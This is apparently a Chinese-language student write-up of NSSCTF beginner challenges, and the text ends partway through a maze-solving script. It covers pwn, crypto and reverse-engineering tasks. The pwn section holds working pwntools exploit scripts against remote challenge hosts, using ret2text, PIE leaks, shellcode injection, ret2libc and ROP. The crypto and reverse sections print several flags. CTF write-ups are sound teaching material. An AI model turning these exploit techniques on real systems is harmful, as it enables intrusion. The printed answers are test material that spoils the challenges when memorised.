NSSCTF{649095a2-cd59-4c3d-b7d8-0ee0f1f70378}

## shell

![](./images/289.webp)

？？没附件？

![](./images/290.webp)

额，这是。。？这。签到题吧，怎么会比刚那题做的人少啊？这都没难度啊

NSSCTF{64a18987-9d10-4bf1-81d0-a5d2a6a74d80}

## ret2text_ez

![](./images/291.webp)

保护

![](./images/292.webp)

![](./images/293.webp)

64位

![](./images/294.webp)

在vuln函数可以找到漏洞点

![](./images/295.png)

0x20+8溢出

![](./images/296.webp)

存在后门函数，我们直接构造漏洞后定位到这边即可，简单题

backdoor地址为0x401196

```
from pwn import *
context.log_level = "debug"
io=remote("node5.anna.nssctf.cn",29705)

padding=0x20+8
backdoor=0x401196

payload = b"a"*padding +p64(backdoor)
io.sendline(payload)

io.interactive()
```

![](./images/297.webp)

NSSCTF{b094eec7-ea92-4af1-b5e0-90b830ff48fe}

## ezpie

![](./images/298.webp)

先看保护，这边开了PIE

![](./images/299.webp)

然后看die

![](./images/300.webp)

这边开了PIE

![](./images/301.webp)

即位置无关可执行文件，这意味着我们不能再直接写地址构造过去

![](./images/302.webp)

NX没开，所以不能构造shellcode

PIE没开，所以不能直接用地址

所以我们只能用已经使用过的函数得到基地址，再利用基地址加偏移地址得到shell地址了

![](./images/303.webp)

当然，利用上述知识，我们也可以直接从main跳到shell，由于相对偏移固定不变，所以我们只要知道main和shell间的相对偏移即可迁移过去

![](./images/304.webp)

利用ida，我们其实可以直接得到这俩中间差了0x80F-0x770=0x9F（readelf读也一样）

一般地址的字符串输出出来都是十位，0x后边跟8位

这边我们要做加法，但是截取之后的地址是带着0x的字符串

所以我们要先int（,16），然后再加9F去

这边不是0x00000770吗mian地址，所以我们就截断70然后要前边的十位即可

main_now = io.recvuntil(‘70’)[-10:]

main_addr = int(main_now,16)

![](./images/305.webp)

别忘了构造溢出

```
from pwn import *
context.log_level = "debug"
io=remote("node7.anna.nssctf.cn",27715)

padding=0x28+4
main_now = io.recvuntil('70')[-10:]
main_addr = int(main_now,16)

payload=b"a"*padding+p32(main_addr+0x9F)
io.sendline(payload)

io.interactive()
```

![](./images/306.webp)

得到flag

NSSCTF{02f1ff7b-26c3-4cbb-91d4-878d66569199}

## getshell2

![](./images/307.webp)

保护：

![](./images/308.webp)

这边可以看到32位，die就省了

![](./images/309.webp)

溢出点还是蛮好找的，就在main函数里的vulnerable函数

padding=0x18+4

![](./images/310.webp)

system里的内容奇奇怪怪（），但是没有别的/bin/sh了

```
ROPgadget --binary service  --string '/bin/sh'
ROPgadget --binary service  --string 'sh'
```

但是搜索可以搜到有’sh’

![](./images/311.webp)

得到sh的地址在0x08048670

那直接32位传参开始了

```
from pwn import *
context.log_level = "debug"
io=remote("node5.anna.nssctf.cn",29307)

padding=0x18+4
system=0x08048529
sh=0x08048670

payload = b"a"*padding+p32(system)+p32(sh)
io.sendline(payload)

io.interactive()
```

![](./images/312.webp)

藏的够深的啊

![](./images/313.webp)

NSSCTF{64d636d0-6ca3-4d28-80de-5d383b93ba0e}

## ret2shellcode

![](./images/314.webp)

保护：

![](./images/315.webp)

给了个c语言的文件

```
#include<stdio.h>
char buff[256];
int main()
{
    setbuf(stdin,0);
    setbuf(stderr,0);
    setbuf(stdout,0);
    mprotect((long long)(&stdout)&0xfffffffffffff000,0x1000,7);
    char buf[256];
    memset(buf,0,0x100);
    read(0,buf,0x110);
    strcpy(buff,buf);
    return 0;
}
```

![](./images/316.webp)

所以看似这边是只有NX保护，但是又用mprotect提高了权限，又用strcpy移动到全局变量所在位置，靠着之前的mprotect变的可执行，于是在这样子的协作下成功让shellcode能用了

![](./images/317.webp)

这边可以看到了经典的栈溢出漏洞

![](./images/318.png)

溢出为padding = 0x100+8

先溢出，然后直接shellcode传上去即可

构造shellcode：

shellcode = asm(shellcraft.sh())

由于代码是把buf复制到buff里边

![](./images/319.png)

所以我们一开始就要输入shellcode，在算上shellcode之后再去溢出，也就是下边这样子

shellcode.ljust((0x100+0x08),b”a”)

最后返回p64(buff)

所以代码也很精简

```
from pwn import *
context(os='linux',arch='amd64',log_level='debug')
io=remote("node5.anna.nssctf.cn",20680)

shellcode=asm(shellcraft.sh())
buff=0x004040A0
payload=shellcode.ljust((0x100+8),b"a")+p64(buff)

io.sendline(payload)
io.interactive()
```

这边这一行很重要context(os=’linux’,arch=’amd64’,log_level=’debug’)

因为shellcode默认干的是32位的，现在我们需要64位需要强调一下

![](./images/320.webp)

![](./images/321.webp)

得到flag：

nssctf{W@rn1ng,Sh31lc0de_inj3ct3r!!!}

## babyarray

![](./images/322.webp)

保护：

![](./images/323.webp)

64位

![](./images/324.webp)

大概意思是我们写的内容（我觉得得是个数字）会存到v4这个地址，最多写0x4+8个内容

![](./images/325.png)

然后呢，这个数字会拿来乘以4后加6295712

而我们第二次输入的东西就到这个大数字的地址

![](./images/326.png)

而我们的目标也挺明确，让a=0

![](./images/327.png)

a现在是恒等于1

地址为0x0601068

所以很明确了啊，我们先构造一个能到0x0601068（即6295656）的输入，再写个0输入

（6295656-6295712）/4

算一下，一开始得输入的是-14

OK构造exp

```
from pwn import *
context(os='linux',arch='amd64',log_level='debug')
io=remote("node4.anna.nssctf.cn",28402)

io.recvuntil("index:")
io.sendline("-14")
io.recvuntil("value:")
io.sendline("0")
print(io.recv())
```

![](./images/328.webp)

NSSCTF{baby_arr@yxxxx}

## PWN1

![](./images/329.webp)

保护：

![](./images/330.webp)

提示Ubuntu 18的时候就该知道了，是64位且要注意栈对齐问题

NX保护了，不能直接构造shellcode，要ROP

![](./images/331.webp)

这个程序的内容大概理解一下也是这样子

![](./images/332.webp)

就是先问你三选一，选3没用，选2就继续问，直到你选1

然后进入加密环节

![](./images/333.webp)

解密环节就是先纯异或，这似乎意味着我们可以把密文拿来加密一遍得到答案

![](./images/334.webp)

额好像有点纰漏，问题不大，不过我没看懂这玩意有啥用这个加密

主要是这题什么都没有，无system无bin_sh，并且具备着puts函数打印泄露

所以这一题基本上考虑就是泄露+ret2libc的结合

加密函数或许是为了给这个gets函数吧，拿来栈溢出用

![](./images/335.webp)

栈溢出的大小是0x50+8

![](./images/336.webp)

这边我们发现程序多次运用puts函数，因此可以利用puts函数来泄露libc地址

构造payload1还需要注意栈对齐，这边利用命令搜索一下rdi和ret的地址

ROPgadget –binary “pwn” –only “pop|ret”

![](./images/337.webp)

所以rdi=0x0400c83

ret=0x04006b9

然后我们即可构造payload1

payload1=b”a”*padding+p64(rdi)+p64(puts_got)+p64(ret)+p64(puts_plt)+p64(main)

![](./images/338.webp)

这边就是上述的payload1大概的内容

注意因为我们这边的栈溢出靠的是gets函数，我们需要有一个gets函数的地方，而这个地方在encrypted函数内部

![](./images/335.webp)

所以我们这边需要注意一下sendline的地址，打好断点

先定位Input your choice!然后输入1

等再一次定位到encrypted说明进入内部了，这个时候再放payload1

```
io.recvuntil("Input your choice!\n")
io.sendline("1")
io.recvuntil("encrypted")
io.sendline(payload1)
```

```
io.sendlineafter('Input your choice!\n',b'1')
io.sendlineafter('encrypted',pay)
```

发完payload1后就要开始搭建2了

这边直接照例截断

puts=u64(io.recvuntil(b’\x7f’)[-6:].ljust(8, b’\x00’))

得到puts的真实地址，因为64位需要截取往前6个字节的数据，数据后方需要补零.ljust(8, b”\x00”))补零之后才能被u64进行小端序转换

得到之后我们直接利用libcsearcher去得到libc库

然后利用puts算出基地址后利用这个得到system和/bin/sh

这边主要麻烦的还是栈对齐问题，这个是心腹大患，我感觉我没法很好的处理，目前一直是在疯狂试错

![](./images/339.webp)

![](./images/340.webp)

![](./images/341.webp)

好吧可以动调然后来看调用的函数看看最后的空间地址是不是8结尾的，是的话得加ret

```
from pwn import *
from LibcSearcher import *
context (os='linux', arch='amd64', log_level='debug')
elf=ELF("./pwn")
io=remote("node5.anna.nssctf.cn",24164)

main = elf.symbols["main"]
puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
padding=0x50+8

rdi=0x0400c83
ret=0x04006b9

payload1=b"a"*padding+p64(rdi)+p64(puts_got)+p64(ret)*2+p64(puts_plt)+p64(main)
#这边的p64(ret)是可以不写的，毕竟乘2和0是一样的
io.recvuntil("Input your choice!\n")
io.sendline(b"1")
io.recvuntil("encrypted")
io.sendline(payload1)

puts=u64(io.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
libc=LibcSearcher("puts",puts)
libc_base=puts-libc.dump("puts")
system=libc_base+libc.dump("system")
bin_sh=libc_base+libc.dump("str_bin_sh")

payload2=b"a"*padding+p64(ret)+p64(rdi)+p64(bin_sh)+p64(system)
io.sendlineafter('Input your choice!\n',b'1')
io.sendlineafter('encrypted',payload2)
#用前边的先recvuntil再sendline也一样

io.interactive()
```

![](./images/342.webp)

成功得到flag：NSSCTF{d637db40-0b4e-45d9-bda3-286d44f6654c}

## ezr0p32

![](./images/343.webp)

保护：

![](./images/344.webp)

32位，看看main函数

![](./images/345.webp)

system函数在这边，溢出点也在这边

![](./images/346.webp)

padding=0x1C+4

那很明确了，只差一个/bin/sh，先搜搜看吧

```
ROPgadget --binary pwn  --string '/bin/sh'
ROPgadget --binary pwn  --string 'sh'
```

![](./images/347.webp)

什么都没有欸，而且题目说不要用libc

![](./images/348.webp)

你看第一个这边还有一个buf，是无栈溢出漏洞的

![](./images/349.webp)

而且ctrl+s搜索之后发现这一块是可写的，我们不需要执行，只要可写就好了

那事情就简单了，先打断点，直接往这边写/bin/sh

然后再往下走，走到栈溢出漏洞所在处，构造栈溢出漏洞，然后32位传参即可

好我们直接写代码

需要的地址：

bss_addr=0x0804A080

system=0x080483D0

OK了，写代码去了

```
from pwn import *
context.log_level="debug"
io=remote("node5.anna.nssctf.cn",25750)

bss_addr=0x0804A080
system=0x080483D0
padding=0x1C+4

io.recvuntil(b"name")
io.sendline(b"/bin/sh")

io.recvuntil(b"now it's your play time~")
payload=b"a"*padding+p32(system)+p32(0)+p32(bss_addr)
io.sendline(payload)

io.interactive()
```

![](./images/350.webp)

得到flag：nssctf{L3arn_R0p_1s_3@5y_but_k33p_is_c00l}

## ezcmp

![](./images/351.webp)

保护：

![](./images/352.webp)

一道动调题

给了一个c

![](./images/353.webp)

是一串加密的代码，这边strcpy会把后边那一串传给buff

然后又去加密buff

最后是用buff和我们的输入去比较，只要相同成功就有system(“/bin/sh”)；了

![](./images/354.webp)

为什么说是一道动调题，主要还是因为这边加密的内容其实是固定的

所以我们是可以动调结束看看最后的加密内容的，然后直接输入加密结果去和加密结果比，肯定一模一样啊

```
chmod 777 ezcmp改一下属性先，不然跑不起来
gdb ezcmp
break main打断点
run跑起来
n一直步过
```

![](./images/355.webp)

一直过到这个strncmp的比较环节

这边可以看到buff的地址，就在下边一行

我们要看的自然是这个下边的内容

直接输入`x/10gx 0x404100`可以查看0x404100即往下数的 ，10个地址的数据（多点，避免看少了）

![](./images/356.webp)

OK啊我们直接复制粘贴payload进去就是了

0x144678aadc0e4072 0x84b6e81a4c7eb0e2

0xf426588abcee2052 0x0000c8cb2c5e90c2

![](./images/357.webp)

这边打上断点

直接写代码

```
from pwn import *
context.log_level="debug"
io=remote("node5.anna.nssctf.cn",21164)

io.recvuntil("GDB-pwndbg maybe useful\n")
payload=p64(0x144678aadc0e4072)+p64(0x84b6e81a4c7eb0e2)+p64(0xf426588abcee2052)+p64(0x0000c8cb2c5e90c2)
io.sendline(payload)

io.interactive()
```

![](./images/358.webp)

得到flag：nssctf{Yo0ur_ggddddb_1s_o00okkk!}

## 不是哥们ret2text还阴啊？

![](./images/359.webp)

保护：

![](./images/360.webp)

这个保护怕是确实有点阴

![](./images/361.webp)

开了影子栈和间接分支跟踪

## find_flag

![](./images/362.webp)

保护：

![](./images/363.webp)

64位，这特么啥？？全开了？？

先ida看看吧

![](./images/364.webp)

直接shift+f12，别的不知道，这个函数有点意思，只要运行这个函数就什么都有了

sub_1229

![](./images/365.webp)

由于保护全开，所以我们必须一个个绕过，首先是还原金丝雀Canary（说起来上边画的是不是就是金丝雀啊。）

（有点太难了，后边再看吧）

# crypto

## crypto1

![](./images/366.webp)

这下和crypto2又差不多了

![](./images/367.webp)

由于e1和e2相乘为3087，因式分解如下，因此应该一个为9一个为343，满足互质，可以利用共模攻击得到m1

![](./images/368.webp)

得如下（哪个是9哪个是343不知道，还要试两次）

![](./images/369.webp)

![](./images/370.webp)

这边引入一个gmpy2.gcdext的函数

由于我们判断出了e1和e2，因此直接利用gcdext搞出三元组

那么返回的后两个值x与y正好拿来分别做次方操作

m=(pow(flag1,x,n)*pow(flag2,y,n))%n

即得m，再看得到flag

读取失败，似乎是出了问题

或许是因为e1和e2不一定就是这样子，那我们尝试别的可能即可，和下边e的学问一样后边开根号也行

![](./images/371.webp)

全部输出

![](./images/372.webp)

找到了flag

NSSCTF{d64dba66-b608-4255-b888-0b0f25c2f90e}

## crypto2

![](./images/373.webp)

不是跟crypto4也太像了吧

n放到yafu试试看yafu-x64 factor(103606706829811720151309965777670519601112877713318435398103278099344725459597221064867089950867125892545997503531556048610968847926307322033117328614701432100084574953706259773711412853364463950703468142791390129671097834871371125741564434710151190962389213898270025272913761067078391308880995594218009110313)

不要残害yafu了实在太大了，我ai跑完了还没转完yafu

![](./images/374.webp)

由于我们几乎知道一切的内容，因此可以利用欧几里得算法解得

![](./images/375.webp)

![](./images/376.webp)

这边是利用的欧几里得算法进行的共模攻击

![](./images/377.webp)

详情见谢晨的，写的挺好的

直接就能解得答案NSSCTF{xxxxx******xxxxx}

## crypto4

![](./images/378.webp)

打开来发现是rsa的题目

![](./images/379.webp)

![](./images/380.webp)

根据这条我们可以得知p为q的下一个素数，又知道pq的乘积n的数值，因此可以利用费马分解法解得p和q

![](./images/381.webp)

写了个费马分解法的代码，直接写入n即可

![](./images/382.webp)

p = 7221289171488727827673517139597844534869368289455419695964957239047692699919030405800116133805855968123601433247022090070114331842771417566928809956045093

q = 7221289171488727827673517139597844534869368289455419695964957239047692699919030405800116133805855968123601433247022090070114331842771417566928809956044421

然后开始老老实实一步步逆推吧

![](./images/383.webp)

目前是flag1 = pow(m1,e,n)，已知flag1，e，n，然后p和q也求出来了，求m1

![](./images/384.webp)

写个代码，填入数字，得到m1为1588629655225338269723988396112253

![](./images/385.webp)

再根据这条，逆推出flag

![](./images/386.webp)

![](./images/387.webp)

解得答案为

![](./images/388.webp)

NSSCTF{no_why}

## crypto6

![](./images/389.webp)

![](./images/390.png)

可以看到这边是将var先base64,然后32,最后16,三重压缩

那我们翻着来,先16解码,再32,再64即可

16解码之后为JZLVK6CNKRATKT2ENN2FUR2NGBGXSMDYLFWVC6SMKRAXOWLKKF2E6VCBO5HVISLXJZVEKMKPI5NGY===

然后32解码为NWUxMTA5ODktZGM0My0xYmQzLTAwYjQtOTAwOTIwNjE1OGZl

最后64解码为5e110989-dc43-1bd3-00b4-9009206158fe

所以答案为NSSCTF{5e110989-dc43-1bd3-00b4-9009206158fe}

## crypto7

![](./images/391.webp)

![](./images/392.webp)

69f7906323b4f7d1e4e972acf4abfbfc

md5解密出md5yyds即可

## happy

![](./images/393.webp)

![](./images/394.webp)

看起来像rsa

下边方程组解出p和q即可

python解得

p = 1158310153629932205401500375817

q = 827089796345539312201480770649

![](./images/395.webp)

解得m为34852863801141329469000105527941672153469

flag为flag{happy_rsa_1}

## base？？

![](./images/396.webp)

![](./images/397.webp)

这不一眼改表吗

JKLMNOxyUVzABCDEFGH789PQIabcdefghijklmWXYZ0123456RSTnopqrstuvw+/=

![](./images/398.webp)

改成这个表直接做

NSSCTF{D0_Y0u_kNoW_Th1s_b4se_map}

## Bigrsa

![](./images/399.webp)

这题也简单，从代码可以看到给了n1和n2，计算它们的最大公约数（GCD），发现共享一个素因子 `p`。然后分别计算 `n1` 和 `n2` 的欧拉函数，并使用扩展欧几里得算法求私钥 `d1` 和 `d2`。最后，按加密顺序的逆序进行两次解密，恢复出原始消息 `m`，并转换为字节串得到 flag。

![](./images/400.webp)

![](./images/401.webp)

然后就解得答案为

![](./images/402.webp)

NSSCTF{qSccmm1WrgvIg2Uq_cZhmqNfEGTz2GV8}

## 拟态签到题

![](./images/403.webp)

![](./images/404.webp)

一看就是base64格式

解得flag{GaqY7KtEtrVIX1Q5oP5iEBRCYXEAy8rT}

![](./images/405.webp)

这也太简单了，怎么可能才24解

## Vigenère

![](./images/406.webp)

题目已经告诉我们这是Vigenère密码了

![](./images/407.webp)

维吉亚娜密码加密含义如下，文件正好有2，应该是一个内容一个密钥

![](./images/408.webp)

密钥被吃掉了

![](./images/409.webp)

当然这题也同样可以用这种[网站](https://www.guballa.de/vigenere-solver)直接爆破出密码和明文

![](./images/410.webp)

爆破出密钥为csuwangjiang

![](./images/411.webp)

得到明文，因此答案为NSSCTF{Whooooooo_U_Gotcha!}

## Is this only base?

![](./images/412.webp)

![](./images/413.png)

上边很像base64，结合下边的23，还有上边=的位置，我怀疑是栅栏23

![](./images/414.webp)

果然，W型栅栏密码中分为23栏的时候正好==都在最后

![](./images/415.webp)

解得如上，似乎不太对，看上去就像凯撒，毕竟已经有形了，至于偏移我猜也是23

果不其然

![](./images/416.webp)

所以答案即为NSSCTF{LeT_Us_H4V3_fU0!!!!!}

##

## md5的破解

![](./images/417.webp)

![](./images/418.webp)

意思是下边这个漏了这些,但是md5算出来应该是跟下边这个496603d6953a15846cd7cc476f146771一样的

![](./images/419.webp)

LitCTF{md5can??3de?rypt213thoughcr?sh}

![](./images/420.webp)

这样子就好了(这ai少写个cr啊)

![](./images/421.webp)

![](./images/422.webp)

NSSCTF{md5can123dexrypt213thoughcrpsh}

## yafu(中级)

![](./images/423.webp)

![](./images/424.webp)

看得出来，要想知道flag还是经典的long_to_bytes(m)

先了解题目的yafu是什么吧

简单的说yafu用于自动整数因式分解，在RSA中，当p、q的取值差异过大或过于相近的时候，使用yafu可以快速的把n值分解出p、q值，原理是使用Fermat方法与Pollard rho方法等。

先下好，可以创个桌面快捷方式

![](./images/425.webp)

![](./images/426.webp)

yafu使用教程如上，尝试yafu分解本题的n

yafu-x64 factor(15241208217768849887180010139590210767831431018204645415681695749294131435566140166245881287131522331092026252879324931622292179726764214435307)

![](./images/427.webp)

解出来那么多

已知c = pow(m,e,n)，已知c、e、n，又已知yafu分解n得到输出如下，即可写出python代码求m值（下边的代码方便看所以我把cen的赋值代码删了，真的要写的话可以要有的啊！）

![](./images/428.webp)

![](./images/429.webp)

答案为NSSCTF{Mu1tiple_3m4ll_prim5_fac7ors_@re_uns4f5}

## factorb（中级）

![](./images/430.webp)

就是为我们介绍了第二种分解n的方案（真不愧是新生赛啊）

<http://www.factordb.com/>

原来这个是个网址吗，也好，一个线上一个线下

![](./images/431.webp)

还是相同步骤，与上题一模一样

![](./images/432.webp)

![](./images/433.webp)

yafu也能出，就是有点慢

填入上题的代码即可275127860351348928173285174381581152299和319576316814478949870590164193048041239

![](./images/434.webp)

代码不写了，一模一样，就这样子解得flag为NSSCTF{factordb!!!}

## e的学问

![](./images/435.webp)

 打开看看

![](./images/436.webp)

这。。是不是全知道了？

但是这边由于e和fn不互质，因此无法运行

只有先除以2，先使其互质（这边很好看出来，如果不行的话还得写代码算一下最大公因数再去除）

因为这边的e除以了2，所以其实是d大了一个平方啊

这边想要m回去必须开平方，我们再将整数转化为平方根即可

![](./images/437.webp)

![](./images/438.webp)

NSSCTF{e_1s_n0t_@_Prime}

## childRSA

![](./images/439.webp)

![](./images/440.webp)

给了nce

看看这边在干什么，显示分别独立生成了两个2048位的p和q

每一次都是先给个2，然后随便抽个小质数（前一万个）与其相乘，乘完比比看有没有到2048位，没到就继续

一直到等于或者超过2048位，这个时候就开始看n+1是不是质数了，如果是输出n+1，如果不是就重新再来一次，一直到找到一个n+1是素数为止，此时输出n+1

![](./images/441.webp)

直接爆破爆破一年估计都出不来

这边引入一种算法叫Pollard’s p-1，大整数分解算法

![](./images/442.webp)

前置知识，超级符合这道题

你看这个p和q正好全都是光滑数，但是不太清楚这个p和q是几smooth数

我们的思路一直都是去求n的因式分解，就是求出n的因子

我们又知道，如果存在一个和n不互质的s，那它肯定和n有公因数啊

通过gcd（s,n）还能求出这个最大公因数

假设有一个p，是n未知的素数，我们直接得到p很难，那我们可以先构造出有这个p因数的s

我们知道x=1（modp）的话，gcd（x-1，n）是n的一个因子

对比费马小定理，a**（p−1）≡1(modp)

对比就知道了，我们知道p就是知道x了

p直接知道很难，但我们可以间接知道p-1的倍数，通过这个构造即可，证明如下

![](./images/443.webp)

B必须满足”大于p-1的所有因子”，如果p−1的因子很大，选择小的B会造成算法求解失败，选择足够大的B会增加算法成功的概率，但那样的话算法的复杂度不比试除法好

![](./images/444.webp)

可以优化一下

![](./images/445.webp)

脚本如上

```
from Cryptodome.Util.number import isPrime, sieve_base as primes, long_to_bytes
import gmpy2

e = 0x10001
n = 32849718197337581823002243717057659218502519004386996660885100592872201948834155543125924395614928962750579667346279456710633774501407292473006312537723894221717638059058796679686953564471994009285384798450493756900459225040360430847240975678450171551048783818642467506711424027848778367427338647282428667393241157151675410661015044633282064056800913282016363415202171926089293431012379261585078566301060173689328363696699811123592090204578098276704877408688525618732848817623879899628629300385790344366046641825507767709276622692835393219811283244303899850483748651722336996164724553364097066493953127153066970594638491950199605713033004684970381605908909693802373826516622872100822213645899846325022476318425889580091613323747640467299866189070780620292627043349618839126919699862580579994887507733838561768581933029077488033326056066378869170169389819542928899483936705521710423905128732013121538495096959944889076705471928490092476616709838980562233255542325528398956185421193665359897664110835645928646616337700617883946369110702443135980068553511927115723157704586595844927607636003501038871748639417378062348085980873502535098755568810971926925447913858894180171498580131088992227637341857123607600275137768132347158657063692388249513
c = 26308018356739853895382240109968894175166731283702927002165268998773708335216338997058314157717147131083296551313334042509806229853341488461087009955203854253313827608275460592785607739091992591431080342664081962030557042784864074533380701014585315663218783130162376176094773010478159362434331787279303302718098735574605469803801873109982473258207444342330633191849040553550708886593340770753064322410889048135425025715982196600650740987076486540674090923181664281515197679745907830107684777248532278645343716263686014941081417914622724906314960249945105011301731247324601620886782967217339340393853616450077105125391982689986178342417223392217085276465471102737594719932347242482670320801063191869471318313514407997326350065187904154229557706351355052446027159972546737213451422978211055778164578782156428466626894026103053360431281644645515155471301826844754338802352846095293421718249819728205538534652212984831283642472071669494851823123552827380737798609829706225744376667082534026874483482483127491533474306552210039386256062116345785870668331513725792053302188276682550672663353937781055621860101624242216671635824311412793495965628876036344731733142759495348248970313655381407241457118743532311394697763283681852908564387282605279108

num = 1
for i in primes:
    num *= i
p = gmpy2.gcd(gmpy2.powmod(2, num, n) - 1+n, n)
q = n // p
d = gmpy2.invert(e, (p - 1) * (q - 1))
m = gmpy2.powmod(c, d, n)

print(long_to_bytes(m))
```

![](./images/446.webp)

得到flag：

NSSCTF{Th3r3_ar3_1ns3cure_RSA_m0duli_7hat_at_f1rst_gl4nce_appe4r_t0_be_s3cur3}

## Crazy_Rsa_Tech

![](./images/447.webp)

# Reverse

## NSSCTF2025入门题目-Base64

![](./images/448.webp)

下载下来是个exe文件，放入ida看看

不用那么麻烦，直接shift+f12，直接看

![](./images/449.webp)

可以看到编码表和内容

我们直接做改表的base64即可

NHPNOt5VdCixcy5JclLJLVHyLyauLMmC3CWeKl4lPRC/

/T+US9VR8WQ7XP6YO5ZN4aM3bL2cK1dJ0eIzfHygGxhFwiEvjDukCtlBsmArnqop

![](./images/450.webp)

得解（补习完就是不一样，看看之前写的太啰嗦了，直接删掉）

NSSCTF{Kind_of_different_Base64}

## NSSCTF2025入门题目-Xor

![](./images/451.webp)

先die

![](./images/452.webp)

64位，放ida即可

![](./images/453.webp)

搜索到核心函数即可

![](./images/454.webp)

就是在和122进行异或操作然后不断和后边的enc_0对比

长度为28

我们动调看看

![](./images/455.webp)

可以看到输入存在了v4

可以写代码去异或结果，这边不可以直接提取内容然后patch进输入，因为是一个个异或完直接检验的，蛮麻烦的

![](./images/456.webp)

提取一下

![](./images/457.webp)

提取

然后编写代码，一一与0x7A异或

![](./images/458.webp)

小小脚本，得到答案

![](./images/459.webp)

NSSCTF{Xor_is_basic_reverse}

## NSSCTF2025入门题目-Rc4

![](./images/460.webp)

真的正好和培训内容一模一样，老师不会就根据这个顺序教的吧

![](./images/461.webp)

![](./images/462.webp)

直接定位，Rc4核心内容还是异或，密钥已经看见了SakuraiCora

![](./images/463.webp)

可以看到Rc4的算法

这是标准Rc4，咱直接脚本做也行

![](./images/464.webp)

密文就在这边，全部填入脚本即可

![](./images/465.webp)

![](./images/466.webp)

NSSCTF{y0u_solved_Rc4!}得解

## NSSCTF2025入门题目-UPX

![](./images/467.webp)

upx加壳，直接upx.exe -d 地址 脱壳即可

![](./images/468.webp)

脱好了

![](./images/469.webp)

main部分在这边，输入19位

最后是把v4在和v6对比，一开始就是在异或而已，跟上题也差不多

![](./images/470.webp)

这边直接提取然后异或去就行

![](./images/471.webp)

![](./images/472.webp)

NSSCTF{this_is_upx}得解

## NSSCTF2025入门题目-ida的使用

![](./images/473.webp)

![](./images/474.webp)

ida的使用

![](./images/475.webp)

上来肯定是定位main函数啦，我们ctrl+F搜一下我们main，然后反编译

flag1就出来了，是教我们f5反编译

NSSCTF{

然后这边给提示了shift+f12，看看字符串就能得到flag2

![](./images/476.webp)

![](./images/477.webp)

flag2：IDA_1s_4_VeRy_Impo

![](./images/478.webp)

来看看flag3的内容

就是教了一些快捷键，我们直接tab加空格，可以看见一串十六进制，对着这个按R即可

![](./images/479.webp)

注意这边是小端序的，是反过来的

flag3：rTant_t0ol_iN_

![](./images/480.webp)

flag4让我们去搜函数吗？

![](./images/481.webp)

果然有一个

![](./images/482.webp)

这边我们进汇编可以看到这边在print nothing，如果能print出flag4就好了

![](./images/483.webp)

即如果call这个函数就好了，我们打断点右键修改一下

![](./images/484.webp)

回车修改，动调

![](./images/485.webp)

动调又变了，继续修改

![](./images/486.webp)

此时动调一直到我们打断点的地方，再步过即可，输出了flag4

总体还挺好玩的

flag4：rever5e_en8ine3ring}

NSSCTF{IDA_1s_4_VeRy_ImporTant_t0ol_iN_rever5e_en8ine3ring}

## NSSCTF2025入门题目-认识asm

![](./images/487.webp)

不能F5反编译了怎么办，那就只能乖乖一个个汇编看了

![](./images/488.webp)

真是有够干净的，真的纯汇编了

![](./images/489.png)

第一块上来先声明了函数enc为公共符号，随后函数开始

首先两个push拿来保存基指针和基址寄存器，而后sub分配栈空间

总体这一块是确立了一个初始环境，把输入的flag指针rcx存入局部变量flag，也就是rbp+10h的位置

随后初始循环变量i再跳到条件变化处，准备开始循环

![](./images/490.webp)

具体内容如上

接下来进入循环

![](./images/491.webp)

这一部分就是循环体，首先读取第i字节和第i+1字节的数值

先利用movzx读取第i字节，存到eax，又mov暂存到了ecx

再利用lea使得rdx=i+1，从而add后eax即为第i+1的值，这个时候movzx eax就能把第i+1的值放到eax里

读完这两个字节之后，选择了把第i+1个字节进行+1操作

之后机型异或计算，第i字节和（第i+1个字节+1）异或

异或完重新放到第一个去，不断循环

![](./images/492.webp)

循环体内容如上

![](./images/493.png)

最后第三步就是判断什么时候断，等flag搞完，最后俩字节不变，就断了，然后最后enc函数加密结束

![](./images/494.webp)

所以我们搞清楚了这个部分的核心内容，最核心的其实就是第二部分的循环加密

得到的enc是正着输出的，所以我们需要反着来，+1变-1

总体不难，只不过一个异或罢了，我们知道第一位是NSSCTF的N

![](./images/495.webp)

写得代码

NSSCTF{ASM_is_crucial_to_Binary~}

## NSSCTF2025入门题目-Unity

![](./images/496.webp)

我们可以在dnspy搜到这个后半部分，但剩下的在dnspy是找不到的

![](./images/497.webp)

![](./images/498.webp)

这边利用Ce很容易就可以改成100

![](./images/499.webp)

发现中间少了一块，在ce搜索即可

![](./images/500.webp)

所以最后答案是NSSCTF{y0u_kn0w_reverse_unity}（这边没看出来少了一段然后交太多次了，现在交不了了，无语了）

## NSSCTF2025入门题目-Debug

![](./images/501.webp)

![](./images/502.webp)

这边可以直接拿windows动调啊

![](./images/503.webp)

主函数有提示，让我按f2对第19行，其实也就是打断点

![](./images/504.webp)

在那边打完断点直接搜字符串即可，简单题

NSSCTF{you_know_debug!!}

## NSSCTF2025入门题目-Maze

![](./images/505.webp)

这边在move_player我们可以看到函数

![](./images/506.webp)

主要意思其实是我们从（1，1）要走到（8，8）,是个很小的地图

![](./images/507.webp)

![](./images/508.webp)

接下来就是找迷宫

![](./images/509.webp)

直接搜就好了

把迷宫搞下来

![](./images/510.webp)

这边直接提取会发现有400个内容，但是根据题意不会那么大

应该是个10*10的才对

这边应该是以四字节命令一位

最后拆出来大致长下边这样子，十个一行排开

0000000000011011101001001010100111101110000100001001110111100100010000011111111000000000100000000000

![](./images/511.png)

我们从（1，1）开始，也就是说这个1是路，0是墙

ssddssaassddddddds

![](./images/512.webp)

OK啊，算个md5就好了

当然了，这题你要是用脚本也一样，跟moectf的一样其实，moectf的难一点

```
from collections import deque

maze = [
        [0, 0, 0, 0, 0, 0, 0, 0, 0, 0],
        [0, 1, 1, 0, 1, 1, 1, 0, 1, 0],
        [0, 1, 0, 0, 1, 0, 1, 0, 1, 0],
        [0, 1, 1, 1, 1, 0, 1, 1, 1, 0],
        [0, 0, 0, 1, 0, 0, 0, 0, 1, 0],
        [0, 1, 1, 1, 0, 1, 1, 1, 1, 0],
        [0, 1, 0, 0, 0, 1, 0, 0, 0, 0],
        [0, 1, 1, 1, 1, 1, 1, 1, 1, 0],
        [0, 0, 0, 0, 0, 0, 0, 0, 1, 0],
        [0, 0, 0, 0, 0, 0, 0, 0, 0, 0]
        ]

start_y, start_x = 1, 1
end_y, end_x = 8, 8
directions = [
    (-1, 0, 'w'),
    (0, -1, 'a'),
    (1, 0, 's'),
    (0, 1, 'd')
]

queue = deque([(start_y, start_x, "", {(start_y, start_x)})])
found = False
path_found = ""

while queue:
    y, x, path, visited = queue.popleft()
